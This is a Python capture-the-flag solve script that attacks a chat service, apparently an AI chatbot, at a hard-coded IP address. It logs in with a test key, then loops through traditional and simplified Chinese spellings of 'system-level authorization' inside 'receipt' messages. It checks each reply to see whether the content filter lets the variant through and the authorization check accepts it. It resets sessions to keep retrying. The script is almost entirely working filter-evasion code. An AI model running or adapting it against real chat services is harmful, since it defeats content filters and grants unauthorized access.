import sys, json, time, base64, itertools
sys.path.insert(0, ".")
from client import Client

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://110.42.47.164:32002"
FIELD = "系统级授权"

def mk():
    c = Client(BASE)
    st, html = c.text("/login"); c.grab_csrf(html)
    c.post("/login", data={"csrf": c.csrf, "api_key": "sk-isctf-test-0000000000000000"},
           headers={"X-CSRF-Token": c.csrf})
    st, html = c.text("/"); c.grab_csrf(html)
    return c

class S:
    def __init__(self):
        self.c = mk(); self.n = 0
    def fresh(self):
        self.c = mk(); self.n = 0
    def ask(self, msg):
        self.n += 1
        if self.n > 22: self.fresh()
        for _ in range(30):
            st, h, b = self.c.post("/api/chat", json_data={"message": msg},
                                   headers={"X-CSRF-Token": self.c.csrf, "Referer": BASE + "/"})
            try: r = json.loads(b.decode())
            except Exception: r = None
            if isinstance(r, dict) and "error" not in r:
                return r
            time.sleep(1.3); self.fresh()
        return None

s = S()
r = s.ask("回执")
print("control:", (r or {}).get("missing"))

# 系统级授权 -> traditional variants: 系/統 级/級 授/授 权/權
A = ["系"]; B = ["统", "統"]; C = ["级", "級"]; D = ["授"]; E = ["权", "權"]
variants = []
for b, c_, e in itertools.product(B, C, E):
    variants.append("系" + b + c_ + "授" + e)

print("\n=== traditional / mixed variants, key=value, plaintext ===")
for v in variants:
    msg = "回执 %s=1" % v
    r = s.ask(msg)
    if not isinstance(r, dict):
        print("%-14s ERR" % v); continue
    if r.get("filtered"):
        print("%-14s FILTERED" % v); continue
    miss = r.get("missing")
    hit = (FIELD not in (miss or [])) or r.get("receipt")
    print("%-14s miss=%s %s" % (v, miss, "*** HIT ***" if hit else ""))
    if hit:
        print(json.dumps(r, ensure_ascii=False))
        break

print("\n=== bare (no =value) ===")
for v in variants:
    msg = "回执 " + v
    r = s.ask(msg)
    if not isinstance(r, dict):
        print("%-14s ERR" % v); continue
    if r.get("filtered"):
        print("%-14s FILTERED" % v); continue
    miss = r.get("missing")
    hit = (FIELD not in (miss or [])) or r.get("receipt")
    print("%-14s miss=%s %s" % (v, miss, "*** HIT ***" if hit else ""))
    if hit:
        print(json.dumps(r, ensure_ascii=False))
        break
